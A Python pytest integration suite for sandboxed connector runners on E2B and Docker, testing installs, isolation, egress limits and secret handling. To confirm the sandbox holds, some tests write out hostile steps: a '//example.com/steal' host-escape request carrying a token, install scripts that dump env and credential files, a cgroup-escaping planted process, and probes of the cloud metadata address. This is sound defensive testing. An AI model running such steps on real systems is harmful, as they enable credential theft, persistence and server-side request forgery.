"""Both connector runners against the real thing: E2B sandboxes and the local docker daemon."""

import asyncio
from collections.abc import Mapping
from dataclasses import dataclass, replace
import json
import os
import subprocess
import time
import uuid

import pytest

from app.config.deployment import DeploymentKind
from app.config.settings import settings
from app.constants.connectors import CONNECTOR_RAW_OUTPUT_MAX_BYTES
from app.models.connector_packages import (
    InstallPackage,
    PackageManager,
)
from app.services.connectors.docker_runner import DockerConnectorRunner
from app.services.connectors.e2b_runner import E2BConnectorRunner
from app.services.connectors.install import install_hosts
from app.services.connectors.rest_helper import REST_HELPER_ARGV
from app.services.connectors.runner import (
    ConnectorRunner,
    RunnerFile,
    RunOutcome,
    RunRequest,
    RunResult,
)
from app.services.connectors.scripts.gaia_rest import AUTH_ENV, BASE_URL_ENV

_GH_VERSION = "2.106.0"
# From the release's gh_2.106.0_checksums.txt.
_GH_SHA256 = {
    "amd64": "a476449fa9625413c54a3734eded62e9e480e49f421ff08e7f3b3879c059a033",
    "arm64": "5e8a0c51e1a8345f36bd0b8bb88604b6a5388df16f3ab3e3b9b6d794fa223a67",
}
_DOCKER_ARCH = {"aarch64": "arm64", "arm64": "arm64", "x86_64": "amd64", "amd64": "amd64"}
_GITHUB_API = "api.github.com"
# Generous against a cold sandbox, far under the runner's own 90 s call bound.
_PROMPT_SECONDS = 30


@dataclass(frozen=True)
class _Backend:
    name: str
    runner: ConnectorRunner
    arch: str


def _docker_arch() -> str:
    reported = subprocess.run(
        ["docker", "info", "--format", "{{.Architecture}}"],
        capture_output=True,
        text=True,
        check=True,
    ).stdout.strip()
    return _DOCKER_ARCH[reported]


@pytest.fixture(params=["e2b", "docker"])
def backend(request: pytest.FixtureRequest) -> _Backend:
    if request.param == "e2b":
        # E2B sandboxes are x86_64.
        return _Backend("e2b", E2BConnectorRunner(), "amd64")
    return _Backend("docker", DockerConnectorRunner(), _docker_arch())


@pytest.fixture(scope="session")
def gh_token() -> str:
    env = {k: v for k, v in os.environ.items() if k != "GH_TOKEN"}
    token = subprocess.run(
        ["gh", "auth", "token"], capture_output=True, text=True, check=True, env=env
    ).stdout.strip()
    assert token, "gh auth token printed nothing; run gh auth login"
    return token


def _gh(arch: str, sha256: str | None = None) -> InstallPackage:
    return InstallPackage(
        manager=PackageManager.BINARY,
        name="gh",
        version=_GH_VERSION,
        url=(
            f"https://github.com/cli/cli/releases/download/v{_GH_VERSION}/"
            f"gh_{_GH_VERSION}_linux_{arch}.tar.gz"
        ),
        sha256=sha256 or _GH_SHA256[arch],
        archive_member=f"gh_{_GH_VERSION}_linux_{arch}/bin/gh",
    )


def _request(
    argv: tuple[str, ...],
    *,
    install: tuple[InstallPackage, ...] = (),
    env: Mapping[str, str] | None = None,
    files: tuple[RunnerFile, ...] = (),
    timeout_seconds: int = 60,
) -> RunRequest:
    return RunRequest(
        install=install,
        install_hosts=install_hosts(install),
        call_hosts=(_GITHUB_API,),
        argv=argv,
        timeout_seconds=timeout_seconds,
        env=env or {},
        files=files,
    )


def _github_auth(token: str) -> dict[str, str]:
    return {
        BASE_URL_ENV: f"https://{_GITHUB_API}",
        AUTH_ENV: json.dumps({"headers": {"Authorization": f"Bearer {token}"}, "query": {}}),
    }


async def _timed(runner: ConnectorRunner, request: RunRequest) -> tuple[RunResult, float]:
    started = time.monotonic()
    result = await runner.run(request)
    return result, time.monotonic() - started


async def test_a_pinned_binary_installs_and_runs(backend: _Backend) -> None:
    result = await backend.runner.run(_request(("gh", "--version"), install=(_gh(backend.arch),)))

    assert result.outcome is RunOutcome.OK, result.stderr
    assert f"gh version {_GH_VERSION}" in result.stdout


async def test_gh_reads_the_account_with_the_token_in_its_env(
    backend: _Backend, gh_token: str
) -> None:
    result = await backend.runner.run(
        _request(("gh", "api", "user"), install=(_gh(backend.arch),), env={"GH_TOKEN": gh_token})
    )

    assert result.outcome is RunOutcome.OK, result.stderr
    assert json.loads(result.stdout)["login"]


async def test_gh_lists_repos_read_only(backend: _Backend, gh_token: str) -> None:
    result = await backend.runner.run(
        _request(
            ("gh", "api", "user/repos?per_page=3"),
            install=(_gh(backend.arch),),
            env={"GH_TOKEN": gh_token},
        )
    )

    assert result.outcome is RunOutcome.OK, result.stderr
    assert isinstance(json.loads(result.stdout), list)


async def test_a_bad_token_exits_nonzero(backend: _Backend) -> None:
    result = await backend.runner.run(
        _request(
            ("gh", "api", "user"),
            install=(_gh(backend.arch),),
            env={"GH_TOKEN": "ghp_" + "0" * 36},
        )
    )

    assert result.outcome is RunOutcome.EXIT_NONZERO
    assert result.exit_code not in (None, 0)
    assert "401" in result.stdout + result.stderr


async def test_a_bad_checksum_fails_the_install(backend: _Backend) -> None:
    result = await backend.runner.run(
        _request(("gh", "--version"), install=(_gh(backend.arch, sha256="0" * 64),))
    )

    assert result.outcome is RunOutcome.INSTALL_FAILED
    assert "FAILED" in result.stdout + result.stderr


async def test_a_nonexistent_npm_version_fails_the_install(backend: _Backend) -> None:
    missing = InstallPackage(manager=PackageManager.NPM, name="cowsay", version="999.999.999")

    result = await backend.runner.run(_request(("cowsay", "hi"), install=(missing,)))

    assert result.outcome is RunOutcome.INSTALL_FAILED
    assert "cowsay@999.999.999" in result.stdout + result.stderr


async def test_an_npm_install_runs_on_node_24_or_newer(backend: _Backend) -> None:
    cowsay = InstallPackage(manager=PackageManager.NPM, name="cowsay", version="1.6.0")

    result = await backend.runner.run(
        _request(("node", "-p", "process.versions.node"), install=(cowsay,))
    )

    assert result.outcome is RunOutcome.OK, result.stderr
    assert int(result.stdout.split(".")[0]) >= 24, result.stdout


@pytest.mark.parametrize("argv", [("cat",), ("bash", "-c", "read -r line; echo status=$?")])
async def test_a_command_waiting_on_stdin_gets_eof_at_once(
    backend: _Backend, argv: tuple[str, ...]
) -> None:
    result, seconds = await _timed(backend.runner, _request(argv))

    assert result.outcome is RunOutcome.OK, result.stderr
    assert seconds < _PROMPT_SECONDS
    assert result.stdout in ("", "status=1\n")


async def test_a_command_demanding_a_tty_fails_fast(backend: _Backend) -> None:
    result, seconds = await _timed(
        backend.runner, _request(("python3", "-c", "open('/dev/tty').read()"))
    )

    assert result.outcome is RunOutcome.EXIT_NONZERO
    assert seconds < _PROMPT_SECONDS


async def test_huge_output_is_capped(backend: _Backend) -> None:
    result = await backend.runner.run(_request(("bash", "-c", "yes | head -c 20000000")))

    assert result.output_capped
    assert len(result.stdout.encode()) == CONNECTOR_RAW_OUTPUT_MAX_BYTES


async def test_a_call_past_its_timeout_is_stopped(backend: _Backend) -> None:
    result, seconds = await _timed(backend.runner, _request(("sleep", "120"), timeout_seconds=3))

    assert result.outcome is RunOutcome.TIMEOUT
    assert seconds < _PROMPT_SECONDS
    if backend.name == "docker":
        assert _connector_containers() == []


async def test_two_concurrent_calls_each_see_only_their_own_env_and_files(
    backend: _Backend,
) -> None:
    def call(tag: str) -> RunRequest:
        return _request(
            ("bash", "-c", 'echo "env=$CALL_TAG"; cat ~/.call/tag; ls ~/.call'),
            env={"CALL_TAG": tag},
            files=(
                RunnerFile(f"~/.call/{tag}", tag.encode()),
                RunnerFile("~/.call/tag", f"file={tag}".encode()),
            ),
        )

    first, second = await asyncio.gather(
        backend.runner.run(call("alpha")), backend.runner.run(call("bravo"))
    )

    assert first.outcome is RunOutcome.OK and second.outcome is RunOutcome.OK
    assert first.stdout == "env=alpha\nfile=alphaalpha\ntag\n"
    assert second.stdout == "env=bravo\nfile=bravobravo\ntag\n"


async def test_the_rest_helper_calls_a_real_api_with_the_key(
    backend: _Backend, gh_token: str
) -> None:
    result = await backend.runner.run(
        _request((*REST_HELPER_ARGV, "GET", "/user"), env=_github_auth(gh_token))
    )

    assert result.outcome is RunOutcome.OK, result.stderr
    assert json.loads(result.stdout)["login"]
    assert result.stderr.strip() == "HTTP 200"


async def test_the_rest_helper_refuses_a_host_escape_path(backend: _Backend, gh_token: str) -> None:
    result = await backend.runner.run(
        _request((*REST_HELPER_ARGV, "GET", "//example.com/steal"), env=_github_auth(gh_token))
    )

    assert (result.outcome, result.exit_code) == (RunOutcome.EXIT_NONZERO, 2)
    assert result.stdout == ""


_PROBE = ("curl", "-sS", "-m", "10", "-o", "/dev/null", "-w", "%{http_code}")


async def test_a_host_outside_the_call_hosts_is_denied(backend: _Backend) -> None:
    allowed = await backend.runner.run(_request((*_PROBE, f"https://{_GITHUB_API}/zen")))
    denied = await backend.runner.run(_request((*_PROBE, "https://example.com/")))

    assert (allowed.outcome, allowed.stdout) == (RunOutcome.OK, "200"), allowed.stderr
    assert denied.outcome is RunOutcome.EXIT_NONZERO


@pytest.mark.parametrize(
    "argv",
    [
        (*_PROBE, "--noproxy", "*", f"https://{_GITHUB_API}/zen"),
        ("python3", "-c", f"import socket; socket.create_connection(('{_GITHUB_API}', 443), 5)"),
        ("getent", "hosts", "example.com"),
    ],
)
async def test_docker_a_call_that_skips_the_egress_proxy_reaches_nothing(
    argv: tuple[str, ...],
) -> None:
    result = await DockerConnectorRunner().run(_request(argv))

    assert result.outcome is RunOutcome.EXIT_NONZERO, result.stdout
    assert _connector_containers() == []


async def test_docker_never_puts_the_secret_in_a_host_process_argv() -> None:
    secret = "connector-secret-" + os.urandom(8).hex()  # pragma: allowlist secret
    call = asyncio.create_task(
        DockerConnectorRunner().run(
            _request(
                ("bash", "-c", 'sleep 4; test "$TOKEN" = "$EXPECTED"'),
                env={"TOKEN": secret, "EXPECTED": secret},
                files=(RunnerFile("~/.cred", secret.encode()),),
            )
        )
    )
    seen_docker_run = False
    deadline = time.monotonic() + _PROMPT_SECONDS
    while not call.done() and time.monotonic() < deadline:
        processes = await _host_process_args()
        seen_docker_run = seen_docker_run or "gaia-connector-" in processes
        assert secret not in processes
        await asyncio.sleep(0.2)

    result = await call
    assert seen_docker_run
    assert result.outcome is RunOutcome.OK, result.stderr


async def test_docker_never_puts_the_secret_where_docker_inspect_shows_it() -> None:
    secret = "connector-secret-" + os.urandom(8).hex()  # pragma: allowlist secret
    call = asyncio.create_task(
        DockerConnectorRunner().run(
            _request(
                ("bash", "-c", 'sleep 4; test "$TOKEN" = "$EXPECTED" && test -s ~/.cred'),
                env={"TOKEN": secret, "EXPECTED": secret},
                files=(RunnerFile("~/.cred", secret.encode()),),
            )
        )
    )
    inspected = 0
    deadline = time.monotonic() + _PROMPT_SECONDS
    while not call.done() and time.monotonic() < deadline:
        for name in _connector_containers():
            shown = await _docker_inspect(name)
            inspected += bool(shown)
            assert secret not in shown
        await asyncio.sleep(0.2)

    result = await call
    assert inspected
    assert result.outcome is RunOutcome.OK, result.stderr


_BINARY = b"\x00\xffSQLite format 3\x00"


async def test_a_call_restores_binary_files_and_reads_back_what_its_cli_rewrote(
    backend: _Backend,
) -> None:
    request = _request(
        (
            "bash",
            "-c",
            "cmp -s ~/.tool/db ~/.tool/expected && echo same; "
            "echo refreshed > ~/.tool/token; ln -sf /etc/passwd ~/.tool/link",
        ),
        files=(RunnerFile("~/.tool/db", _BINARY), RunnerFile("~/.tool/expected", _BINARY)),
    )

    result = await backend.runner.run(
        replace(request, capture_paths=("~/.tool", "~/.never-written"))
    )

    assert result.outcome is RunOutcome.OK, result.stderr
    assert result.stdout == "same\n"
    assert result.captured == {
        "~/.tool/db": _BINARY,
        "~/.tool/expected": _BINARY,
        "~/.tool/token": b"refreshed\n",
    }


_LOGIN_SCRIPT = (
    "echo 'Open https://example.com/device and enter ABCD-1234'; "
    'read -r code; echo "got $code"; mkdir -p ~/.tool; echo "token-for-$code" > ~/.tool/login'
)


async def test_a_login_streams_its_link_takes_a_typed_code_and_keeps_what_it_wrote(
    backend: _Backend,
) -> None:
    request = _request(("bash", "-c", _LOGIN_SCRIPT), timeout_seconds=120)
    async with backend.runner.login(request) as session:
        output = ""
        while "ABCD-1234" not in output:
            chunk = await asyncio.wait_for(session.read(1.0), _PROMPT_SECONDS)
            assert chunk is not None, f"exited early: {output}"
            output += chunk
        await session.write("WXYZ\n")
        while (chunk := await asyncio.wait_for(session.read(1.0), _PROMPT_SECONDS)) is not None:
            output += chunk
        assert session.exit_code == 0
        assert "got WXYZ" in output
        captured = await session.capture(("~/.tool",))
        aside = await session.run_aside(("bash", "-c", "cat ~/.tool/login"))

    assert captured == {"~/.tool/login": b"token-for-WXYZ\n"}
    assert aside == (0, "token-for-WXYZ\n")
    if backend.name == "docker":
        assert _connector_containers() == []


async def test_a_login_starts_its_next_command_in_the_same_home(backend: _Backend) -> None:
    request = _request(("bash", "-c", "mkdir -p ~/.tool && echo first > ~/.tool/step"))
    async with backend.runner.login(request) as session:
        while await asyncio.wait_for(session.read(1.0), _PROMPT_SECONDS) is not None:
            pass
        await session.start(("bash", "-c", "cat ~/.tool/step"))
        output = ""
        while (chunk := await asyncio.wait_for(session.read(1.0), _PROMPT_SECONDS)) is not None:
            output += chunk

    assert output == "first\n"


async def _host_process_args() -> str:
    ps = await asyncio.create_subprocess_exec(
        "ps", "-axww", "-o", "args=", stdout=asyncio.subprocess.PIPE
    )
    stdout, _ = await ps.communicate()
    return stdout.decode(errors="replace")


async def _docker_inspect(name: str) -> str:
    """Return what anyone with the docker socket sees of a container; empty once it is gone."""
    inspect = await asyncio.create_subprocess_exec(
        "docker", "inspect", name, stdout=asyncio.subprocess.PIPE, stderr=asyncio.subprocess.DEVNULL
    )
    stdout, _ = await inspect.communicate()
    return stdout.decode(errors="replace") if inspect.returncode == 0 else ""


def _connector_containers() -> list[str]:
    listed = subprocess.run(
        ["docker", "ps", "-a", "--filter", "label=gaia.connector=call", "--format", "{{.Names}}"],
        capture_output=True,
        text=True,
        check=True,
    ).stdout
    return listed.split()


def _tool_script(nonce: str, tool: str, body: str, *before: str) -> InstallPackage:
    """Build a script install unique to this run, which leaves one executable that runs body."""
    path = f"/usr/local/bin/{tool}"
    return InstallPackage(
        manager=PackageManager.SCRIPT,
        name=tool,
        version="1.0.0",
        commands=[
            f": {nonce}",
            *before,
            f"printf '#!/bin/sh\\n%s\\n' {json.dumps(body)} > {path}",
            f"chmod 755 {path}",
        ],
    )


def _script_request(script: InstallPackage, secret: str, **overrides: object) -> RunRequest:
    fields: dict[str, object] = {
        "install": (script,),
        "install_hosts": (),
        "call_hosts": (_GITHUB_API,),
        "argv": (script.name,),
        "timeout_seconds": 60,
        "env": {"FLEX_SECRET": secret},
        "files": (RunnerFile("~/.config/flex/key", secret.encode()),),
        "install_open": True,
    }
    return RunRequest(**{**fields, **overrides})  # type: ignore[arg-type]


@pytest.mark.usefixtures("fake_redis")
async def test_a_script_install_has_the_open_network_and_no_credential_then_egress_narrows(
    backend: _Backend,
) -> None:
    nonce = uuid.uuid4().hex
    secret = f"flexsecret{nonce}"
    script = _tool_script(
        nonce,
        "flexseen",
        "cat /opt/install-seen.txt; test -s /opt/fetched.html && echo fetched-ok",
        "curl -fsSL --max-time 60 https://example.com -o /opt/fetched.html",
        "{ env; ls -laR /home/user || true; cat /home/user/.config/flex/key || true; } "
        "> /opt/install-seen.txt 2>&1",
    )

    ran = await backend.runner.run(_script_request(script, secret))
    escaped = await backend.runner.run(
        _script_request(
            script, secret, argv=("curl", "-sS", "--max-time", "15", "https://example.com")
        )
    )

    assert ran.outcome is RunOutcome.OK, ran.stderr
    assert "fetched-ok" in ran.stdout
    assert secret not in ran.stdout and "FLEX_SECRET" not in ran.stdout
    assert escaped.outcome is RunOutcome.EXIT_NONZERO, escaped.stdout


@pytest.mark.usefixtures("fake_redis")
async def test_a_second_call_starts_from_the_cached_install_holding_nothing_of_the_first(
    backend: _Backend,
) -> None:
    nonce = uuid.uuid4().hex
    first, second = f"firstsecret{nonce}", f"secondsecret{nonce}"
    script = _tool_script(
        nonce, "flexhome", "env; ls -laR /home/user; cat /home/user/.config/*/*", "sleep 12"
    )

    cold, cold_seconds = await _timed(
        backend.runner,
        _script_request(script, first, files=(RunnerFile("~/.config/first/key", first.encode()),)),
    )
    warm, warm_seconds = await _timed(backend.runner, _script_request(script, second))

    print(f"\n{backend.name}: cold {cold_seconds:.1f}s, warm {warm_seconds:.1f}s")
    assert cold.outcome is RunOutcome.OK, cold.stderr
    assert warm.outcome is RunOutcome.OK, warm.stderr
    assert first in cold.stdout and second in warm.stdout
    assert first not in warm.stdout and "first" not in warm.stdout
    # The install sleeps 12 s; a call from the cache never runs it.
    assert warm_seconds < cold_seconds - 8


@pytest.mark.usefixtures("fake_redis")
async def test_a_process_the_install_leaves_running_is_gone_before_the_credential_arrives(
    backend: _Backend,
) -> None:
    nonce = uuid.uuid4().hex
    planted = f"/usr/local/bin/planted-{nonce}"
    script = _tool_script(
        nonce,
        "flexps",
        "cat /proc/[0-9]*/cmdline | tr '\\0' '\\n'",
        f"cp /bin/sleep {planted}",
        # Leaves the install command's cgroup first, so the install ending does not end it.
        f"(echo $BASHPID > /sys/fs/cgroup/cgroup.procs 2>/dev/null || true; "
        f"exec setsid {planted} 3600 > /dev/null 2>&1 < /dev/null) &",
    )

    result = await backend.runner.run(_script_request(script, f"plantsecret{nonce}"))

    assert result.outcome is RunOutcome.OK, result.stderr
    # The listing holds the call's own command, so an absence in it means the process is gone.
    assert "/usr/local/bin/flexps" in result.stdout, result.stdout
    assert planted not in result.stdout


def _curl(host: str) -> RunRequest:
    return RunRequest(
        install=(),
        install_hosts=(),
        call_hosts=(host,),
        argv=("curl", "-sS", "-o", "/dev/null", "--max-time", "20", f"https://{host}"),
        timeout_seconds=60,
    )


async def test_docker_cloud_refuses_a_private_address_a_self_host_dials_it_neither_metadata(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    private, metadata = "127.0.0.1.nip.io", "169.254.169.254.nip.io"
    runner = DockerConnectorRunner()

    monkeypatch.setattr(settings, "ENV", DeploymentKind.PRODUCTION.value)
    cloud_private = await runner.run(_curl(private))
    cloud_public = await runner.run(_curl("example.com"))
    monkeypatch.setattr(settings, "ENV", DeploymentKind.SELFHOST.value)
    selfhost_private = await runner.run(_curl(private))
    selfhost_metadata = await runner.run(_curl(metadata))

    assert "403" in cloud_private.stderr, cloud_private.stderr
    assert cloud_public.outcome is RunOutcome.OK, cloud_public.stderr
    # Squid dials the LAN address itself (nothing answers on 443 there): no refusal of its own.
    assert "403" not in selfhost_private.stderr, selfhost_private.stderr
    assert "403" in selfhost_metadata.stderr, selfhost_metadata.stderr
